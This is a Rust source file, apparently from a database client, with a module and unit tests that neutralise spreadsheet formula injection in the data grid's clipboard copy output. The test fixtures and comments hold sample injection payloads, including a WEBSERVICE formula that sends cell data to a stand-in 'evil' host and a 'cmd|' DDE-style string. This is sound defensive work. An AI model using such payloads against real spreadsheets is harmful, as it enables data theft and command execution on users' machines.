//! Spreadsheet-formula neutralization for the data grid clipboard writers.
//!
//! #10542 neutralized formula injection in the CSV/TSV **file** exporters. The grid's
//! clipboard writers are a separate code path (`dbx_sql::data_grid_extractors`), so a
//! cell copied out of the grid and pasted into Excel was still emitted verbatim:
//! `=WEBSERVICE("https://evil")` executed on paste. This module closes that gap.
//!
//! The guard is applied to the **cell values before extraction** rather than to the
//! rendered output, so no delimited text has to be re-parsed. That keeps this module
//! free of any knowledge of separators, quote policies, the NULL sentinel, or
//! per-extractor escaping rules: the extractors keep owning all of that, and only the
//! text they are about to treat as a spreadsheet cell is prefixed.
//!
//! `dbx_sql_data` cannot depend on `dbx_formats` (the workspace enforces a one-way
//! boundary between those two leaf crates), so this shim lives one level up in
//! `dbx-core`, which already depends on `dbx-formats` and re-exports
//! `data_grid_extractors`. It shares the [`needs_formula_guard`] predicate with the
//! file exporters, so "does this text need a guard" is answered in exactly one place.
//!
//! It deliberately does **not** reuse [`dbx_formats::csv_export::push_formula_guard`],
//! whose extra branch doubles a literal leading apostrophe (`'+8613…` → `''+8613…`).
//! That doubling exists so DBX's own CSV importer, which strips one apostrophe, can
//! read the value back. The clipboard has no such reader: the spreadsheet is the
//! consumer, and Excel keeps a leading apostrophe as literal data on both paste and
//! CSV open (measured on Excel 16.0 — pasting `''+8613800000000` stores both
//! apostrophes, pasting `'+8613800000000` stores one). Doubling here would therefore
//! add a visible apostrophe rather than preserve the value. The two paths legitimately
//! differ because only one of them has a matching un-guard step.
//!
//! Only the extractors whose output lands in a spreadsheet are guarded. SQL, JSON,
//! XML, HTML, Markdown and the raw extractor must stay byte-exact: prefixing a SQL
//! statement or a JSON document would corrupt it.

use dbx_formats::csv_export::needs_formula_guard;
use dbx_sql::data_grid_extractors::{DataGridExtractRequest, DataGridExtractorId, DataGridHeaderFormat};
use serde_json::Value;

/// Extractors whose output is pasted straight into a spreadsheet cell grid.
///
/// TSV is the grid's default multi-cell copy and is the most exposed of these: Excel
/// evaluates any pasted field that starts with a trigger character. `PipeSeparated`
/// and `Dsv` are the same shape. The one-row and CSV writers are RFC4180 records, so
/// Excel treats their fields the same way.
///
/// Written as an exhaustive match with no `_` arm on purpose. The extractor dispatch
/// in `dbx-sql-data` is exhaustive too, so a new variant already fails to build there;
/// this is the cross-crate half of that contract. Without it, a variant added for a
/// new spreadsheet-bound format would be handled by the dispatch yet silently skip the
/// guard here, because nothing in `dbx-core` would mention it.
fn is_spreadsheet_extractor(extractor: DataGridExtractorId) -> bool {
    match extractor {
        DataGridExtractorId::Tsv
        | DataGridExtractorId::TsvWithHeaders
        | DataGridExtractorId::Csv
        | DataGridExtractorId::CsvWithHeaders
        | DataGridExtractorId::PipeSeparated
        | DataGridExtractorId::Dsv
        | DataGridExtractorId::OneRow => true,

        // Not spreadsheet cells: a leading apostrophe would corrupt the document or
        // the statement, and the raw extractor must stay byte-exact.
        DataGridExtractorId::Raw
        | DataGridExtractorId::Json
        | DataGridExtractorId::JsonLines
        | DataGridExtractorId::SqlInList
        | DataGridExtractorId::SqlInserts
        | DataGridExtractorId::SqlDeletes
        | DataGridExtractorId::SqlDeletesInserts
        | DataGridExtractorId::SqlUpdates
        | DataGridExtractorId::SqlSelect
        | DataGridExtractorId::WhereClause
        | DataGridExtractorId::Markdown
        | DataGridExtractorId::Html
        | DataGridExtractorId::Xml
        | DataGridExtractorId::Pretty
        | DataGridExtractorId::Dbunit
        | DataGridExtractorId::Php => false,
    }
}

/// Returns the request with spreadsheet-triggering text cells prefixed by `'`.
///
/// This is a no-op for every non-spreadsheet extractor, and for numbers, booleans and
/// NULL (which never start with a trigger character and must keep their JSON types so
/// the extractors' numeric formatting is unchanged). Negative decimal text cells
/// (drivers deliver DECIMAL/NUMERIC/BIGINT as strings) are also left alone: the shared
/// [`needs_formula_guard`] predicate exempts whole-string numeric literals, so a
/// copied `-1` stays `-1` while `-2+1+cmd|…` stays neutralized.
///
/// Text that starts with `@` but is not followed by an ASCII token is left alone too:
/// `@` only forms an Excel expression when an ASCII name, reference, number or operator
/// follows it (`@WEBSERVICE("…")`, `@SUM(1)`, `@A1` are all still neutralized), while
/// `@冯十二` -- the shape Oracle data commonly has -- cannot evaluate and must reach the
/// clipboard verbatim instead of gaining a visible apostrophe.
pub fn neutralize_spreadsheet_formulas(mut request: DataGridExtractRequest) -> DataGridExtractRequest {
    if !is_spreadsheet_extractor(request.extractor) {
        return request;
    }

    // Column headers are pasted into the same sheet and are plain strings.
    for column in &mut request.columns {
        if needs_formula_guard(&column.display_name) {
            column.display_name.insert(0, '\'');
        }
        if request.options.dsv.header_format == DataGridHeaderFormat::Description
            || request.options.dsv.header_format == DataGridHeaderFormat::NameAndDescriptionTwoRows
        {
            if let Some(description) = &mut column.description {
                if needs_formula_guard(description) {
                    description.insert(0, '\'');
                }
            }
        }
    }

    for row in &mut request.rows {
        for cell in row.iter_mut() {
            guard_string_cell(cell);
        }
    }

    request
}

/// Prefixes a text cell in place. Non-string values are left untouched: a JSON number
/// such as `-4` is data, not a formula, and the extractors already render it without
/// quotes. Arrays and objects are rendered as JSON by the extractors and start with
/// `[` or `{`, so they can never trigger a formula either.
fn guard_string_cell(cell: &mut Value) {
    let Value::String(text) = cell else {
        return;
    };
    if needs_formula_guard(text) {
        text.insert(0, '\'');
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use dbx_sql::data_grid_extractors::{DataGridExtractColumn, DataGridSelectionKind};
    use serde_json::json;

    fn request(extractor: DataGridExtractorId, rows: Vec<Vec<Value>>) -> DataGridExtractRequest {
        DataGridExtractRequest {
            version: dbx_sql::data_grid_extractors::DATA_GRID_EXTRACTOR_CONTRACT_VERSION,
            extractor,
            destination: dbx_sql::data_grid_extractors::DataGridExtractDestination::Clipboard,
            database_type: None,
            identifier_quote: None,
            compatibility_mode: None,
            table_meta: None,
            source_table_name: None,
            columns: vec![DataGridExtractColumn {
                display_name: "value".to_string(),
                source_name: Some("value".to_string()),
                source_index: 0,
                data_type: None,
                description: None,
            }],
            selected_column_indexes: vec![0],
            rows,
            selection_kind: DataGridSelectionKind::Cells,
            options: Default::default(),
            transposed_markdown: None,
            spatial_columns: None,
            spatial_values: None,
        }
    }

    fn neutralize(extractor: DataGridExtractorId, rows: Vec<Vec<Value>>) -> Vec<Value> {
        neutralize_spreadsheet_formulas(request(extractor, rows)).rows.into_iter().flatten().collect()
    }

    #[test]
    fn spreadsheet_extractors_neutralize_every_trigger_character() {
        // The OWASP character set, plus the leading-space bypass it also documents.
        for value in ["=1+1", "+cmd", "-cmd", "@SUM(1)", "\tcmd", "\rcmd", " =cmd", "  -cmd"] {
            for extractor in [
                DataGridExtractorId::Tsv,
                DataGridExtractorId::TsvWithHeaders,
                DataGridExtractorId::Csv,
                DataGridExtractorId::CsvWithHeaders,
                DataGridExtractorId::PipeSeparated,
                DataGridExtractorId::Dsv,
                DataGridExtractorId::OneRow,
            ] {
                let out = neutralize(extractor, vec![vec![json!(value)]]);
                assert_eq!(out[0], json!(format!("'{value}")), "extractor {extractor:?} must neutralize {value:?}");
            }
        }
    }

    #[test]
    fn non_spreadsheet_extractors_stay_byte_exact() {
        // A leading apostrophe would corrupt SQL, JSON and markup.
        for extractor in [
            DataGridExtractorId::SqlInList,
            DataGridExtractorId::SqlInserts,
            DataGridExtractorId::SqlDeletes,
            DataGridExtractorId::SqlUpdates,
            DataGridExtractorId::SqlSelect,
            DataGridExtractorId::WhereClause,
            DataGridExtractorId::Json,
            DataGridExtractorId::JsonLines,
            DataGridExtractorId::Xml,
            DataGridExtractorId::Html,
            DataGridExtractorId::Markdown,
            // `Pretty` is a fixed-width ASCII table for terminal display; a leading
            // apostrophe would shift its columns out of alignment.
            DataGridExtractorId::Pretty,
            DataGridExtractorId::Raw,
        ] {
            let out = neutralize(extractor, vec![vec![json!("=1+1")]]);
            assert_eq!(out[0], json!("=1+1"), "extractor {extractor:?} must not be guarded");
        }
    }

    #[test]
    fn raw_multiline_sql_keeps_tabs_and_apostrophes_without_formula_guards() {
        let lines = ["CREATE view v_Test as", "\tselect 'quoted' as value", "-- \"keep quotes\""];
        let request = request(DataGridExtractorId::Raw, lines.iter().map(|line| vec![json!(line)]).collect());
        let guarded = neutralize_spreadsheet_formulas(request);
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("raw SQL extraction");
        assert_eq!(result.text, lines.join("\n"));
    }

    #[test]
    fn text_without_a_trigger_character_is_untouched() {
        // Only the trigger set is neutralized; a value that merely contains an
        // apostrophe (but does not start with one) is already plain text to Excel.
        for value in ["plain", "a=b", "1'2", "'plain", "x@y.com", "", "NULL", "  plain"] {
            let out = neutralize(DataGridExtractorId::Tsv, vec![vec![json!(value)]]);
            assert_eq!(out[0], json!(value), "{value:?} must not be guarded");
        }
    }

    #[test]
    fn clipboard_does_not_double_a_literal_leading_apostrophe() {
        // The file exporters double a literal leading apostrophe (`'+8613…` becomes
        // `''+8613…`) because DBX's own CSV importer strips one apostrophe back off.
        // The clipboard has no importer, and Excel keeps a leading apostrophe as
        // literal data on both paste and CSV open (Excel 16.0: pasting `''+8613…`
        // stores both, pasting `'+8613…` stores one). Doubling here would add a
        // visible apostrophe, so these values must come out exactly as stored.
        for value in ["'+8613800000000", "''-edge", "'=SUM(A1)", "'@x"] {
            let out = neutralize(DataGridExtractorId::Tsv, vec![vec![json!(value)]]);
            assert_eq!(out[0], json!(value), "{value:?} must reach the sheet unchanged, not doubled");
        }
    }

    #[test]
    fn non_text_values_keep_their_json_type() {
        // Numbers must not gain an apostrophe: they are data, and the extractors
        // render them without quotes.
        let out = neutralize(
            DataGridExtractorId::Tsv,
            vec![vec![json!(-4), json!(0.5), json!(true), Value::Null, json!([1, -2])]],
        );
        assert_eq!(out[0], json!(-4));
        assert_eq!(out[1], json!(0.5));
        assert_eq!(out[2], json!(true));
        assert_eq!(out[3], Value::Null);
        assert_eq!(out[4], json!([1, -2]));
    }

    #[test]
    fn negative_decimal_text_cells_are_copied_verbatim() {
        // 回归：驱动把 DECIMAL/NUMERIC/BIGINT 以字符串下发（PG numeric、MySQL
        // DECIMAL 都是 Value::String），负值曾因 `-` 触发符被复制成 `'-1`。
        // 整串数字字面量豁免；超 Excel 15 位精度、`+` 号形态与注入载荷仍守卫。
        for extractor in [DataGridExtractorId::Tsv, DataGridExtractorId::Csv, DataGridExtractorId::PipeSeparated] {
            let out = neutralize(
                extractor,
                vec![vec![
                    json!("-1"),
                    json!("-123.45"),
                    json!("-9223372036854775808"),
                    json!("+8613800000000"),
                    json!("-2+1+cmd|'x'"),
                ]],
            );
            assert_eq!(out[0], json!("-1"), "extractor {extractor:?}");
            assert_eq!(out[1], json!("-123.45"), "extractor {extractor:?}");
            assert_eq!(out[2], json!("'-9223372036854775808"), "extractor {extractor:?}");
            assert_eq!(out[3], json!("'+8613800000000"), "extractor {extractor:?}");
            assert_eq!(out[4], json!("'-2+1+cmd|'x'"), "extractor {extractor:?}");
        }
    }

    #[test]
    fn grid_tsv_copy_of_a_negative_decimal_stays_a_plain_number() {
        // 端到端：多格复制（默认 smart → TSV）里负 decimal 文本不再带 `'`。
        let guarded = neutralize_spreadsheet_formulas(request(DataGridExtractorId::Tsv, vec![vec![json!("-1.23")]]));
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("TSV extraction");
        assert_eq!(result.text, "-1.23");
    }

    #[test]
    fn at_sign_before_non_ascii_text_is_copied_verbatim() {
        // 回归：Oracle 文本列里 `@` 开头的值（`@冯十二`）复制整列时曾被写成 `'@冯十二`。
        // `@` 后没有 ASCII 记号时 Excel 里没有可求值的表达式；`@` + ASCII 记号
        // （函数调用、引用、数字）仍是公式执行面，必须继续中和。
        for extractor in [DataGridExtractorId::Tsv, DataGridExtractorId::Csv, DataGridExtractorId::PipeSeparated] {
            let out = neutralize(
                extractor,
                vec![vec![json!("@冯十二"), json!("@"), json!("@张三@李四"), json!("@SUM(1)"), json!("@A1")]],
            );
            assert_eq!(out[0], json!("@冯十二"), "extractor {extractor:?}");
            assert_eq!(out[1], json!("@"), "extractor {extractor:?}");
            assert_eq!(out[2], json!("@张三@李四"), "extractor {extractor:?}");
            assert_eq!(out[3], json!("'@SUM(1)"), "extractor {extractor:?}");
            assert_eq!(out[4], json!("'@A1"), "extractor {extractor:?}");
        }
    }

    #[test]
    fn grid_tsv_copy_of_an_at_prefixed_text_stays_verbatim() {
        // 端到端：复现反馈的整列复制形态（多格复制 → TSV），`@冯十二` 必须原样输出。
        let guarded = neutralize_spreadsheet_formulas(request(
            DataGridExtractorId::Tsv,
            vec![vec![json!("张三1")], vec![json!("@冯十二")]],
        ));
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("TSV extraction");
        assert_eq!(result.text, "张三1\n@冯十二");
    }

    #[test]
    fn spreadsheet_headers_are_neutralized() {
        for extractor in [DataGridExtractorId::TsvWithHeaders, DataGridExtractorId::CsvWithHeaders] {
            let mut request = request(extractor, vec![vec![json!(1)]]);
            request.columns[0].display_name = "-total".to_string();
            let guarded = neutralize_spreadsheet_formulas(request);
            assert_eq!(guarded.columns[0].display_name, "'-total", "extractor {extractor:?}");
        }
    }

    #[test]
    fn description_headers_are_guarded_only_when_they_are_the_effective_header() {
        let mut request = request(DataGridExtractorId::CsvWithHeaders, vec![vec![json!(1)]]);
        request.columns[0].display_name = "value".into();
        request.columns[0].description = Some("=SUM(A1)".into());
        request.options.dsv.header_format = DataGridHeaderFormat::Description;
        let guarded = neutralize_spreadsheet_formulas(request.clone());
        assert_eq!(guarded.columns[0].description.as_deref(), Some("'=SUM(A1)"));
        assert_eq!(dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).unwrap().text, "'=SUM(A1)\n1");

        request.options.dsv.header_format = DataGridHeaderFormat::Both;
        let guarded = neutralize_spreadsheet_formulas(request);
        assert_eq!(guarded.columns[0].description.as_deref(), Some("=SUM(A1)"));
    }

    #[test]
    fn non_spreadsheet_headers_are_untouched() {
        let mut request = request(DataGridExtractorId::SqlInserts, vec![vec![json!(1)]]);
        request.columns[0].display_name = "-total".to_string();
        let guarded = neutralize_spreadsheet_formulas(request);
        assert_eq!(guarded.columns[0].display_name, "-total");
    }

    /// End-to-end: what the clipboard writer actually emits. Without the guard this
    /// is what Excel evaluates on paste.
    #[test]
    fn grid_clipboard_output_no_longer_carries_an_executable_formula() {
        let payload = "=WEBSERVICE(\"https://evil/?d=\"&A1)";
        for (extractor, separator) in [(DataGridExtractorId::Tsv, "\t"), (DataGridExtractorId::PipeSeparated, "|")] {
            // The first cell is a plain id; the second is the injected formula.
            let mut request = request(extractor, vec![vec![json!(1), json!(payload)]]);
            request.columns[0].source_index = 0;
            request.selected_column_indexes = vec![0, 1];
            request.columns.push(DataGridExtractColumn {
                display_name: "formula".to_string(),
                source_name: Some("formula".to_string()),
                source_index: 1,
                data_type: None,
                description: None,
            });
            let guarded = neutralize_spreadsheet_formulas(request);
            let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded)
                .expect("plain delimited extraction");

            assert_eq!(result.text, format!("1{separator}'{payload}"));
            // The dangerous shape must no longer appear at the start of any field.
            assert!(
                !result.text.contains(&format!("{separator}{payload}")),
                "extractor {extractor:?} left an executable field: {:?}",
                result.text
            );
        }
    }

    /// The guard must not disturb the quoting rules the extractors already own.
    #[test]
    fn grid_clipboard_keeps_existing_escaping_and_null_behavior() {
        // TSV emits an embedded quote verbatim; the guard is orthogonal to that.
        let guarded = neutralize_spreadsheet_formulas(request(DataGridExtractorId::Tsv, vec![vec![json!(r#""abc""#)]]));
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("TSV extraction");
        assert_eq!(result.text, "\"abc\"");

        // NULL still becomes the bare sentinel, not a guarded string.
        let guarded = neutralize_spreadsheet_formulas(request(
            DataGridExtractorId::Csv,
            vec![vec![Value::Null], vec![json!("NULL")]],
        ));
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("CSV extraction");
        assert_eq!(result.text, "NULL\n\"NULL\"");

        // A negative number must stay a number: no apostrophe is added.
        let guarded = neutralize_spreadsheet_formulas(request(DataGridExtractorId::Tsv, vec![vec![json!(-4)]]));
        let result = dbx_sql::data_grid_extractors::extract_data_grid_selection(guarded).expect("TSV extraction");
        assert_eq!(result.text, "-4");
    }
}
